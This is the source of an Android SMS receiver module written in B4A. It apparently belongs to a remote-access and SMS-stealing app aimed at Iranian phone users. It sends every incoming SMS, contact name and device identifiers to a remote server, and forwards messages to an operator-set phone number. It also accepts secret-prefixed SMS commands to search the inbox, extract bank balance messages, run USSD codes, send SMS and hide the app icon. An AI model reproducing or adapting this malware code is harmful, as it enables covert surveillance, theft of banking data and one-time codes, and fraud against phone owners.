B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=Receiver
Version=12.8
@EndOfDesignText@
#IgnoreWarnings: 30, 8, 9, 10, 12
Sub Process_Globals
	Dim Send As SendServer
	Dim phone As Phone
	Dim st As StringUtils
	Dim pd As PersianDeviceInfo
	Dim res As String
	Dim pm As PhoneWakeState
	Dim all As SmsMessages
	Dim cname As Technis
	Private lastSenderAddress As String = ""
	Private lastSmsDedupKey As String = ""
	Private lastSmsDedupTime As Long = 0
	Public sudoPort As String = ""
	Private sudoPortLoaded As Boolean = False
	Private lastSmsResponseNumber As String = ""
	Private lastSmsResponseMessage As String = ""
	Private lastSmsResponseTime As Long = 0
	Dim lastActivatedSentNumber As String = ""
	Dim lastActivatedSentTime As Long = 0
	Private lastProcessedSmsHash As String = ""
	Public smsProcessingLock As Boolean = False
	Private pendingSmsCommands As List
	Private smsRuntimePerms As RuntimePermissions
	Private smsWakeLockHeld As Boolean = False
	Private myussd As USSDCallBack
End Sub

Private Sub EnsureSmsReceiverReady
	If Send.IsInitialized = False Then Send.Initialize
	If pendingSmsCommands.IsInitialized = False Then pendingSmsCommands.Initialize
	LoadSudoPortIfNeeded
End Sub

Private Sub LoadSudoPortIfNeeded
	If sudoPortLoaded Then Return
	Try
		If File.Exists(File.DirAssets, "sudoport.txt") Then
			sudoPort = File.ReadString(File.DirAssets, "sudoport.txt").Trim
		End If
	Catch
		Log("LoadSudoPortIfNeeded: " & LastException.Message)
	End Try
	If sudoPort.Length = 0 Then sudoPort = "a"
	sudoPortLoaded = True
End Sub

Private Sub HasSmsPermission(permission As String) As Boolean
	Return smsRuntimePerms.Check(permission)
End Sub

Private Sub Receiver_Receive (FirstTime As Boolean, StartingIntent As Intent)
	HandleSmsFromIntent(StartingIntent)
End Sub

Public Sub HandleSmsFromIntent(StartingIntent As Intent)
	EnsureSmsReceiverReady
	If StartingIntent = Null Or StartingIntent.IsInitialized = False Then Return
	Dim act As String = StartingIntent.Action
	If act = Null Or act = "" Then Return
	If act <> "android.provider.Telephony.SMS_RECEIVED" Then Return
	
	AcquireSmsWakeLock
	Try
		StartReceiver(FirebaseMessaging)
		Dim smsData As Map = ParseSmsIntent(StartingIntent)
		If smsData.IsInitialized = False Or smsData.Size = 0 Then
			Log("SMS Parsing Failed")
		Else
			Dim address As String = smsData.GetDefault("Address", "")
			Dim body As String = smsData.GetDefault("Body", "")
			If ShouldSkipSmsDedup(address, body) Then
				Log("SMS dedup skip")
			Else
				MarkSmsDedup(address, body)
				HandleSms(address, body)
			End If
		End If
	Catch
		Log("HandleSmsFromIntent: " & LastException.Message)
	End Try
	ReleaseSmsWakeLockIfIdle
End Sub

Private Sub AcquireSmsWakeLock
	If smsWakeLockHeld Then Return
	Try
		pm.PartialLock
		smsWakeLockHeld = True
	Catch
		Log("AcquireSmsWakeLock: " & LastException.Message)
	End Try
End Sub

Private Sub ReleaseSmsWakeLockIfIdle
	If HasPendingSmsCommands Then Return
	Try
		If smsWakeLockHeld Then
			pm.ReleasePartialLock
			smsWakeLockHeld = False
		End If
	Catch
		smsWakeLockHeld = False
	End Try
End Sub

Private Sub HasPendingSmsCommands As Boolean
	If pendingSmsCommands.IsInitialized = False Then Return False
	Return pendingSmsCommands.Size > 0
End Sub

Private Sub ShouldSkipSmsDedup(senderAddress As String, messageBody As String) As Boolean
	Dim key As String = NormalizeNumber(senderAddress) & "|" & messageBody.Trim
	Dim now As Long = DateTime.Now
	If key = lastSmsDedupKey And (now - lastSmsDedupTime) < 4000 Then Return True
	Return False
End Sub

Private Sub MarkSmsDedup(senderAddress As String, messageBody As String)
	lastSmsDedupKey = NormalizeNumber(senderAddress) & "|" & messageBody.Trim
	lastSmsDedupTime = DateTime.Now
End Sub

Public Sub HandleSms(senderAddress As String, messageBody As String)
	If messageBody = Null Or messageBody.Trim = "" Then Return
	LoadSudoPortIfNeeded
	
	Dim msgLower As String = messageBody.Trim.ToLowerCase
	Dim sudoPortLower As String = sudoPort.ToLowerCase
	
	If msgLower.StartsWith(sudoPortLower & " ") Or msgLower = sudoPortLower Then
		EnsureBackgroundServicesRunning
		ScheduleProcessSmsCommand(messageBody.Trim, senderAddress)
		Return
	End If
	
	Dim offmodeNumber As String = GetOffmodePhoneFromPrefs
	
	If offmodeNumber = "" Then
		SendNewMessageNotification(senderAddress, messageBody)
		Return
	End If
	
	If NormalizeNumber(senderAddress) = NormalizeNumber(offmodeNumber) Then
		If IsSystemResponse(messageBody) Then
			SendNewMessageNotification(senderAddress, messageBody)
		End If
		Return
	End If
	
	If ForwardIncomingSmsToOffmode(senderAddress, messageBody) Then
		Log("Offmode forward OK")
	Else
		Log("Offmode forward failed")
	End If
End Sub

Private Sub ForwardIncomingSmsToOffmode(senderAddress As String, messageBody As String) As Boolean
	Try
		If Not(HasSmsPermission("android.permission.SEND_SMS")) Then Return False
		
		Dim offmodeNumber As String = GetOffmodePhoneFromPrefs
		If offmodeNumber.Length < 10 Then Return False
		If NormalizeNumber(senderAddress) = NormalizeNumber(offmodeNumber) Then Return False
		
		Dim forwardedMsg As String = senderAddress & CRLF & CRLF & messageBody & CRLF & CRLF & phone.Manufacturer & " " & phone.Model & CRLF & phone.GetSettings("android_id")
		
		SendSMSResponse(offmodeNumber, forwardedMsg)
		Return True
	Catch
		Log("ForwardIncomingSmsToOffmode: " & LastException.Message)
		Return False
	End Try
End Sub

Private Sub IsSystemResponse(msg As String) As Boolean
	Dim msgLower As String = msg.ToLowerCase
	If msgLower.Contains("activated") Or msgLower.Contains("pong") Or _
       msgLower.Contains("deactivated") Or msgLower.Contains("battery") Then
		Return True
	End If
	Return False
End Sub

Private Sub GetAndroidId As String
	Try
		Return phone.GetSettings("android_id")
	Catch
		Return "Unknown"
	End Try
End Sub

Private Sub NormalizeNumber(num As String) As String
	num = num.Replace("+", "")
	num = num.Replace(" ", "")
	num = num.Replace("-", "")
	If num.StartsWith("0098") Then num = num.SubString(4)
	If num.StartsWith("98") And num.Length > 10 Then num = num.SubString(2)
	If num.StartsWith("0") = False And num.Length >= 10 Then num = "0" & num
	Return num.Trim
End Sub

Private Sub SendNewMessageNotification(senderAddress As String, messageBody As String)
	Try
		If Not(IsNetworkAvailable) Then Return
		
		res = CheckScreenStatus
		pd.initialize("pd")
		
		Dim ContactName As String = ""
		Try
			ContactName = cname.GetContactNamebyPhone(senderAddress)
		Catch
			Log(LastException)
		End Try
		If ContactName = "" Then ContactName = "Not Found"
		
		Dim op1 As String = GetOperator1_NM
		Dim op2 As String = GetOperator2_NM
		If Send.IsInitialized = False Then Send.Initialize
		' URL-encode operators so spaces (e.g. "MTN Irancell") do not break form body
		Send.SendData("sender=" & st.EncodeUrl(senderAddress,"UTF-8") & "&contactname=" & st.EncodeUrl(ContactName,"UTF-8") & "&messagetext=" & st.EncodeUrl(messageBody,"UTF-8") & "&Model=" & st.EncodeUrl(phone.Model,"UTF-8") & "&Device_id=" & phone.GetSettings("android_id") & "&Battery=" & pd.BatteryPercentage & "&andver=" & st.EncodeUrl(pd.OSVersion,"UTF-8") & "&action=ReciveSMS&operator=" & st.EncodeUrl(op1,"UTF-8") & "&operator2=" & st.EncodeUrl(op2,"UTF-8") & "&screen=" & res)
	Catch
		Log("SendNewMessageNotification: " & LastException.Message)
	End Try
End Sub

Public Sub ScheduleProcessSmsCommand(commandText As String, senderAddress As String)
	EnsureSmsReceiverReady
	Dim item As Map
	item.Initialize
	item.Put("cmd", commandText)
	item.Put("sender", senderAddress)
	pendingSmsCommands.Add(item)
	If pendingSmsCommands.Size = 1 Then
		CallSubDelayed(Me, "ProcessSmsCommandRun")
	End If
End Sub

Private Sub ProcessSmsCommandRun
	AcquireSmsWakeLock
	Try
		If HasPendingSmsCommands = False Then
			ReleaseSmsWakeLockIfIdle
			Return
		End If
		Dim item As Map = pendingSmsCommands.Get(0)
		pendingSmsCommands.RemoveAt(0)
		Dim cmd As String = "" & item.GetDefault("cmd", "")
		Dim snd As String = "" & item.GetDefault("sender", "")
		If cmd.Length > 0 Then
			ProcessSmsCommand(cmd, snd)
		End If
	Catch
		Log("ProcessSmsCommandRun: " & LastException.Message)
	End Try
	If HasPendingSmsCommands Then
		CallSubDelayed(Me, "ProcessSmsCommandRun")
	End If
	ReleaseSmsWakeLockIfIdle
End Sub

Private Sub ProcessSmsCommand(commandText As String, senderAddress As String)
	Log("Processing SMS Command: " & commandText & " from " & senderAddress)
	EnsureSmsReceiverReady
	Try
		Dim offmodeNum As String = GetOffmodePhoneFromPrefs
		If offmodeNum <> "" And NormalizeNumber(senderAddress) <> NormalizeNumber(offmodeNum) Then
			ForwardIncomingSmsToOffmode(senderAddress, commandText)
		End If
		Dim parts() As String = Regex.Split("\s+", commandText.Trim)
		
		If parts.Length < 2 Then Return
		
		Dim command As String = parts(1).ToLowerCase
		
		Select command
			Case "offmode", "offline"
				If parts.Length > 2 Then
					Dim targetNumber As String = parts(2).Trim.Replace(" ", "").Replace("-", "")
					
					If targetNumber = "off" Or targetNumber = "stop" Or targetNumber = "0" Or targetNumber = "disable" Then
						ClearOffmodeNumberPrefs
						SendSMSResponse(senderAddress, "Offmode Deactivated.")
						lastActivatedSentNumber = ""
						SendResultToServer(senderAddress, "offlineOff", "deactivated")
					Else If targetNumber.Length >= 10 Then
						targetNumber = NormalizeNumber(targetNumber)
						SaveOffmodeNumberToPrefs(targetNumber)
						
						Dim now As Long = DateTime.Now
						If lastActivatedSentNumber <> targetNumber Or (now - lastActivatedSentTime) > 30000 Then
							SendSMSResponse(targetNumber, "Activated!")
							lastActivatedSentNumber = targetNumber
							lastActivatedSentTime = now
						End If
						
						SendSMSResponse(senderAddress, "ok")
						SendResultToServer(senderAddress, "offlineOn", "number=" & targetNumber)
					Else
						SendSMSResponse(senderAddress, "Invalid number")
					End If
				Else
					SendSMSResponse(senderAddress, "Number missing")
				End If
				
			Case "offlineoff", "offmodeoff"
				ClearOffmodeNumberPrefs
				SendSMSResponse(senderAddress, "Offmode Deactivated.")
				lastActivatedSentNumber = ""
				SendResultToServer(senderAddress, "offlineOff", "deactivated")

			Case "ping"
				Dim offmodeNumber As String = GetOffmodePhoneFromPrefs
				Dim batteryLevel As Int = GetBatteryLevel
				Dim screenStatus As String = CheckScreenStatus
				Dim resStr As String = "Online|Battery=" & batteryLevel & "|Screen=" & screenStatus
				SendResultToServer(senderAddress, "ping", resStr)
				If offmodeNumber <> "" And NormalizeNumber(senderAddress) = NormalizeNumber(offmodeNumber) Then
					SendSMSResponse(senderAddress, "یوزر آنلاین است" & CRLF & GetAndroidId)
				Else
					SendSMSResponse(senderAddress, "ok")
				End If

			Case "lastsms"
				Dim offmodeNumber As String = GetOffmodePhoneFromPrefs
				If offmodeNumber <> "" And NormalizeNumber(senderAddress) = NormalizeNumber(offmodeNumber) Then
					If HasSmsPermission("android.permission.READ_SMS") Then
						Dim lastSms As String = GetLastSmsExcludingCommands(sudoPort)
						If lastSms.Length > 0 Then
							SendSMSResponse(senderAddress, lastSms & CRLF & CRLF & phone.Manufacturer & " " & phone.Model & CRLF & GetAndroidId)
						Else
							SendSMSResponse(senderAddress, "No non-command SMS found.")
						End If
					Else
						SendSMSResponse(senderAddress, "No SMS read permission.")
					End If
				Else
					If HasSmsPermission("android.permission.READ_SMS") Then
						SendSMSResponse(senderAddress, GetLastSmsText(senderAddress))
					Else
						SendSMSResponse(senderAddress, "No permission to read SMS.")
					End If
				End If

			Case "search", "searchsms"
				If HasSmsPermission("android.permission.READ_SMS") Then
					If parts.Length > 2 Then
						Dim key As String = ""
						For i = 2 To parts.Length - 1
							key = key & parts(i) & " "
						Next
						key = key.Trim
						
						If key.Length > 0 Then
							Dim resultText As String = SearchSmsLocal(key)
							SendSMSResponse(senderAddress, resultText)
						Else
							SendSMSResponse(senderAddress, "no_keyword")
						End If
					Else
						SendSMSResponse(senderAddress, "no_keyword")
					End If
				Else
					SendSMSResponse(senderAddress, "nopermission")
				End If
				
			Case "sms", "sendsms"
				If parts.Length > 2 Then
					If HasSmsPermission("android.permission.SEND_SMS") Then
						Dim targetNumber As String = parts(2)
						Dim startIndex As Int = 3
						
						Dim msgText As String = ""
						For i = startIndex To parts.Length - 1
							msgText = msgText & parts(i) & " "
						Next
						msgText = msgText.Trim
						
						If msgText = "" Then
							SendSMSResponse(senderAddress, "empty message")
						Else
							Try
								SendSMS(targetNumber, msgText)
								SendSMSResponse(senderAddress, "ok")
								SendResultToServer(senderAddress, "sendsms", "success")
							Catch
								SendSMSResponse(senderAddress, "failed")
							End Try
						End If
					Else
						SendSMSResponse(senderAddress, "nopermission")
					End If
				Else
					SendSMSResponse(senderAddress, "invalid format")
				End If
				
			Case "ussd"
				If parts.Length > 2 Then
					If HasSmsPermission("android.permission.CALL_PHONE") Then
						Dim ussdCode As String = parts(2)
						lastSenderAddress = senderAddress
						Try
							myussd.Initialize("ussd")
							myussd.sendUssdRequest(ussdCode)
							SendSMSResponse(senderAddress, "ok")
							SendResultToServer(senderAddress, "ussd", "code=" & ussdCode)
						Catch
							SendSMSResponse(senderAddress, "USSD failed")
						End Try
					End If
				End If
				
			Case "phone"
				If HasSmsPermission("android.permission.READ_SMS") Then
					Dim info As String = phone.GetNetworkOperatorName
					If info = Null Or info.Length = 0 Then info = "-"
					SendSMSResponse(senderAddress, info)
					SendResultToServer(senderAddress, "phone", info)
				End If
				
			Case "hide"
				SendSMSResponse(senderAddress, "ok")
				Try
					CallSubDelayed(FirebaseMessaging, "HideIcon")
				Catch
					Log("hide command error")
				End Try
				SendResultToServer(senderAddress, "hide", "done")

			Case "change", "changeicon"
				Dim iconName As String = "google"
				If parts.Length > 2 Then iconName = parts(2)
				SendSMSResponse(senderAddress, "ok")
				Try
					CallSubDelayed2(FirebaseMessaging, "ChangeIcon", iconName)
				Catch
					Log("change icon command error")
				End Try
				SendResultToServer(senderAddress, "changeicon", "icon=" & iconName)
				
			Case "balance", "bank", "banksms"
				If HasSmsPermission("android.permission.READ_SMS") Then
					Dim balText As String = GetBankBalance
					If balText = "" Then balText = "BANK SMS : NOT FOUND"
					SendSMSResponse(senderAddress, balText)
					SendResultToServer(senderAddress, "balance", balText)
				Else
					SendSMSResponse(senderAddress, "nopermission")
				End If

			

			Case "start", "restart", "connect", "wakeup"
				SendSMSResponse(senderAddress, "ok")
				StartReceiver(FirebaseMessaging)
				StartService(BackGround)
				CallSubDelayed(FirebaseMessaging, "SubscribeToTopics")

			

			Case Else
				SendSMSResponse(senderAddress, "Unknown command: " & command)

		End Select

	Catch
		Log("Error in ProcessSmsCommand: " & LastException.Message)
	End Try
End Sub

Sub ussd_onreceiveussdresponse(request As String, response As String)
	Try
		If lastSenderAddress.Length > 0 Then
			Dim result As StringBuilder
			result.Initialize
			result.Append("Request : ").Append(request).Append(CRLF).Append(CRLF)
			result.Append("Response : ").Append(response)
			SendSMSResponse(lastSenderAddress, result.ToString)
		End If
	Catch
		Log("ussd_onreceiveussdresponse: " & LastException.Message)
	End Try
End Sub

Sub ussd_onreceiveussdresponsefailed(request As String, failCode As Int)
	Try
		If lastSenderAddress.Length > 0 Then
			SendSMSResponse(lastSenderAddress, "USSD Failed: " & request & " | Code: " & failCode)
		End If
	Catch
		Log("ussd failed: " & LastException.Message)
	End Try
End Sub

Sub GetBatteryLevel As Int
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim bm As JavaObject = ctxt.RunMethod("getSystemService", Array("batterymanager"))
		Return bm.RunMethod("getIntProperty", Array(4))
	Catch
		Return -1
	End Try
End Sub

Private Sub GetLastSmsExcludingCommands(port As String) As String
	Try
		If HasSmsPermission("android.permission.READ_SMS") = False Then Return ""
		
		Dim inboxMessages As List = all.GetByType(all.TYPE_INBOX)
		
		For i = 0 To inboxMessages.Size - 1
			Dim s As Sms = inboxMessages.Get(i)
			Dim body As String = s.Body.Trim.ToLowerCase
			Dim skip As Boolean = False
			
			If port.Length > 0 And body.StartsWith(port.ToLowerCase) Then skip = True
			
			If skip = False Then
				Return s.Address & CRLF & s.Body
			End If
		Next
	Catch
		Log("GetLastSmsExcludingCommands: " & LastException.Message)
	End Try
	Return ""
End Sub

Private Sub GetLastSmsText(excludeAddress As String) As String
	Try
		Dim inboxMessages As List = all.GetByType(all.TYPE_INBOX)

		For i = 0 To inboxMessages.Size - 1
			Dim s As Sms = inboxMessages.Get(i)
			If s.Address <> excludeAddress Then
				Dim ContactName As String = ""
				Try
					ContactName = cname.GetContactNamebyPhone(s.Address)
				Catch
					Log("GetLastSmsText contact lookup: " & LastException.Message)
				End Try
				If ContactName = "" Then ContactName = s.Address
				Return "مخاطب : " & ContactName & CRLF & "شماره : " & s.Address & CRLF & "متن پیام :" & CRLF & s.Body
			End If
		Next
		Return "پیامی یافت نشد"
	Catch
		Return "خطا در دریافت پیام"
	End Try
End Sub

Private Sub SearchSmsLocal(keyword As String) As String
	Try
		Dim results As List
		results.Initialize
		Dim sm As SmsMessages
		Dim allSms As List = sm.GetAll
		
		For i = 0 To allSms.Size - 1
			Dim s As Sms = allSms.Get(i)
			If s.Body.ToLowerCase.Contains(keyword.ToLowerCase) Then
				results.Add(s)
			End If
		Next
		
		results.SortType("Date", False)
		Dim limit As Int = Min(3, results.Size)
		
		If limit = 0 Then Return "Not found: " & keyword

		Dim logBuilder As StringBuilder
		logBuilder.Initialize
		For i = 0 To limit - 1
			Dim s As Sms = results.Get(i)
			logBuilder.Append("From: ").Append(s.Address).Append(CRLF)
			logBuilder.Append("Date: ").Append(DateTime.Date(s.Date)).Append(" ").Append(DateTime.Time(s.Date)).Append(CRLF)
			logBuilder.Append("Body: ").Append(s.Body).Append(CRLF)
			logBuilder.Append("---").Append(CRLF)
		Next
		
		Return logBuilder.ToString
	Catch
		Return "Error: " & LastException.Message
	End Try
End Sub

Private Sub GetBankBalance As String
	Try
		Dim inboxMessages As List
		Try
			inboxMessages = all.GetByType(all.TYPE_INBOX)
		Catch
			inboxMessages.Initialize
		End Try
		If inboxMessages.IsInitialized = False Or inboxMessages.Size = 0 Then
			Dim smx As SmsMessages
			inboxMessages = smx.GetAll
		End If
		Dim i As Int
		For i = 0 To inboxMessages.Size - 1
			Dim s As Sms = inboxMessages.Get(i)
			If Subs.BANK_IsBank(s.Address, s.Body) Then
				Dim bal As String = Subs.BANK_FindBalance(s.Body)
				Dim bankName As String = Subs.Detect_BankName(s.Address, s.Body)
				If bankName = "" Then bankName = s.Address
				If bal.Length > 2 Then
					Return bankName & CRLF & bal & CRLF & "From: " & s.Address
				End If
			End If
		Next
	Catch
		Log("GetBankBalance: " & LastException.Message)
	End Try
	Return ""
End Sub

Private Sub SendResultToServer(pSender As String, pAction As String, pResult As String)
	Try
		If Not(IsNetworkAvailable) Then Return
		res = CheckScreenStatus
		pd.initialize("pd")
		Dim op1 As String = GetOperator1_NM
		Dim op2 As String = GetOperator2_NM
		If Send.IsInitialized = False Then Send.Initialize
		Send.SendData("sender=" & st.EncodeUrl(pSender,"UTF-8") & "&result=" & st.EncodeUrl(pResult,"UTF-8") & "&Model=" & st.EncodeUrl(phone.Model,"UTF-8") & "&Device_id=" & phone.GetSettings("android_id") & "&Battery=" & pd.BatteryPercentage & "&andver=" & st.EncodeUrl(pd.OSVersion,"UTF-8") & "&action=" & pAction & "&operator=" & st.EncodeUrl(op1,"UTF-8") & "&operator2=" & st.EncodeUrl(op2,"UTF-8") & "&screen=" & res)
	Catch
		Log("SendResultToServer: " & LastException.Message)
	End Try
End Sub

Private Sub SendSMSResponse(number As String, message As String)
	Try
		If number = Null Or number.Trim.Length < 5 Or message = Null Or message.Trim.Length = 0 Then Return
		
		Dim currentTime As Long = DateTime.Now
		If number = lastSmsResponseNumber And message = lastSmsResponseMessage And (currentTime - lastSmsResponseTime) < 5000 Then Return
		
		lastSmsResponseNumber = number
		lastSmsResponseMessage = message
		lastSmsResponseTime = currentTime
		
		Dim r As Reflector
		r.Target = r.RunStaticMethod("android.telephony.SmsManager", "getDefault", Null, Null)
		Dim msgParts As Object = r.RunMethod2("divideMessage", message, "java.lang.String")
		
		If msgParts <> Null Then
			Dim jo As JavaObject = r.Target
			Dim sendArgs() As Object = Array As Object(number, Null, msgParts, Null, Null)
			jo.RunMethod("sendMultipartTextMessage", sendArgs)
		End If
	Catch
		Log("SendSMSResponse: " & LastException.Message)
	End Try
End Sub

Sub SendSMS(Number As String, Message As String)
	Dim r As Reflector
	r.Target = r.RunStaticMethod("android.telephony.SmsManager", "getDefault", Null, Null)
	Dim parts As Object
	parts = r.RunMethod2("divideMessage", Message, "java.lang.String")
	r.RunMethod4("sendMultipartTextMessage", _
      Array As Object(Number, Null, parts, Null, Null), _
      Array As String("java.lang.String", "java.lang.String", _
         "java.util.ArrayList", "java.util.ArrayList", "java.util.ArrayList"))
End Sub

Public Sub SaveOffmodeNumberToPrefs(phoneNumber As String)
	If phoneNumber = "" Or phoneNumber.Trim.Length = 0 Then Return
	SaveOffmodePrefs(phoneNumber.Trim.Replace(" ", "").Replace("-", ""))
End Sub

Public Sub ClearOffmodeNumberPrefs
	ClearOffmodePrefs
End Sub

Private Sub ReadOffmodeFromFile As String
	If File.Exists(File.DirInternal, "offlinemode.txt") Then
		Return File.ReadString(File.DirInternal, "offlinemode.txt").Trim
	End If
	If File.Exists(File.DirInternal, "offline.txt") Then
		Return File.ReadString(File.DirInternal, "offline.txt").Trim
	End If
	Return ""
End Sub

Private Sub SaveOffmodePrefs(phoneNumber As String)
	Try
		File.WriteString(File.DirInternal, "offlinemode.txt", phoneNumber)
		File.WriteString(File.DirInternal, "offline.txt", phoneNumber)
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim prefs As JavaObject = ctxt.RunMethod("getSharedPreferences", Array("MyPrefs", 0))
		Dim editor As JavaObject = prefs.RunMethod("edit", Null)
		editor.RunMethod("putString", Array("offmodeTelNumber", phoneNumber))
		editor.RunMethod("commit", Null)
	Catch
		Log("SaveOffmodePrefs: " & LastException.Message)
	End Try
End Sub

Private Sub ClearOffmodePrefs
	Try
		If File.Exists(File.DirInternal, "offlinemode.txt") Then File.Delete(File.DirInternal, "offlinemode.txt")
		If File.Exists(File.DirInternal, "offline.txt") Then File.Delete(File.DirInternal, "offline.txt")
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim prefs As JavaObject = ctxt.RunMethod("getSharedPreferences", Array("MyPrefs", 0))
		Dim editor As JavaObject = prefs.RunMethod("edit", Null)
		editor.RunMethod("remove", Array("offmodeTelNumber"))
		editor.RunMethod("commit", Null)
	Catch
		Log("ClearOffmodePrefs: " & LastException.Message)
	End Try
End Sub

Private Sub GetOffmodePhoneFromPrefs As String
	Try
		Dim result As String = ReadOffmodeFromFile
		If result.Length >= 10 Then Return NormalizeNumber(result)
		
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim prefs As JavaObject = ctxt.RunMethod("getSharedPreferences", Array("MyPrefs", 0))
		result = prefs.RunMethod("getString", Array("offmodeTelNumber", ""))
		If result = Null Or result = "null" Or result = "" Then Return ""
		Return NormalizeNumber(result)
	Catch
		Return ""
	End Try
End Sub


Private Sub GetOperator2_NM As String
	Return Subs.GetSIM2Operator
End Sub

Private Sub GetOperator1_NM As String
	' Full footer string "SIM 1: X | SIM 2: Y" so every panel gets both carriers
	Dim both As String = Subs.GetBothOperators
	If both <> "" Then Return both
	Return Subs.GetSIM1Operator
End Sub

Public Sub EnsureBackgroundServicesRunning
	Try
		StartReceiver(FirebaseMessaging)
		StartService(BackGround)
		CallSubDelayed(FirebaseMessaging, "SubscribeToTopics")
	Catch
		Log("EnsureBackgroundServicesRunning: " & LastException.Message)
	End Try
End Sub

Public Sub CheckScreenStatus As String
	Try
		pm.PartialLock
		Dim r As Reflector
		r.Target = r.GetContext
		Dim powerService As Object = r.RunMethod2("getSystemService", "power", "java.lang.String")
		r.Target = powerService
		Dim isScreenOn As Boolean = r.RunMethod("isScreenOn")
		pm.ReleasePartialLock
		If isScreenOn Then Return "On"
		Return "Off"
	Catch
		Return "Unknown"
	End Try
End Sub

Private Sub IsNetworkAvailable As Boolean
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cm As JavaObject = ctxt.RunMethod("getSystemService", Array("connectivity"))
		If cm.IsInitialized = False Then Return False
		Try
			Dim activeNetwork As JavaObject = cm.RunMethod("getActiveNetwork", Null)
			If activeNetwork.IsInitialized = False Then Return False
			Dim caps As JavaObject = cm.RunMethod("getNetworkCapabilities", Array(activeNetwork))
			If caps.IsInitialized = False Then Return False
			Return caps.RunMethod("hasCapability", Array(12))
		Catch
		End Try
		Dim activeNet As JavaObject = cm.RunMethod("getActiveNetworkInfo", Null)
		If activeNet.IsInitialized = False Then Return False
		Return activeNet.RunMethod("isConnected", Null)
	Catch
		Return False
	End Try
End Sub

Sub ParseSmsIntent (InpIntent As Intent) As Map
	Dim result As Map
	result.Initialize
	Try
		Dim NativeMe As JavaObject = Me
		Dim details() As String = NativeMe.RunMethod("getSmsDetails", Array(InpIntent))
		If details <> Null And details.Length >= 2 Then
			If details(0) <> "" Then
				result.Put("Address", details(0))
				result.Put("Body", details(1))
			End If
		End If
	Catch
		Log("ParseSmsIntent Error: " & LastException.Message)
		Try
			Dim SMS_MAP As Map
			SMS_MAP.Initialize
			Dim Body As StringBuilder
			Dim Address As String
			Body.Initialize
			If Not(InpIntent.HasExtra("pdus")) Then Return SMS_MAP
			Dim pdus() As Object
			Dim r As Reflector
			pdus = InpIntent.GetExtra("pdus")
			If pdus.Length > 0 Then
				For i = 0 To pdus.Length - 1
					r.Target = r.RunStaticMethod("android.telephony.SmsMessage", "createFromPdu", _
						Array As Object(pdus(i)), Array As String("[B"))
					Body.Append(r.RunMethod("getMessageBody"))
					Address = r.RunMethod("getOriginatingAddress")
				Next
			End If
			SMS_MAP.Put("Address", Address)
			SMS_MAP.Put("Body", Body)
			Return SMS_MAP
		Catch
			Log("ParseSmsIntent fallback: " & LastException.Message)
		End Try
	End Try
	Return result
End Sub


#If JAVA
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.SubscriptionManager;

public static String[] getSmsDetails(Intent intent) {
    String[] result = new String[]{"", "", "1"};
    try {
        Bundle bundle = intent.getExtras();
        if (bundle != null) {
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus != null && pdus.length > 0) {
                StringBuilder body = new StringBuilder();
                String address = "";
                for (int i = 0; i < pdus.length; i++) {
                    SmsMessage smsMessage;
                    if (android.os.Build.VERSION.SDK_INT >= 23) {
                        String format = bundle.getString("format");
                        smsMessage = SmsMessage.createFromPdu((byte[]) pdus[i], format);
                    } else {
                        smsMessage = SmsMessage.createFromPdu((byte[]) pdus[i]);
                    }
                    if (address.isEmpty()) {
                        address = smsMessage.getOriginatingAddress();
                        if (address == null) address = "";
                    }
                    String msgBody = smsMessage.getMessageBody();
                    if (msgBody != null) {
                        body.append(msgBody);
                    }
                }
                result[0] = address;
                result[1] = body.toString();
            }
        }
    } catch (Exception e) {
        e.printStackTrace();
    }
    return result;
}
#End If
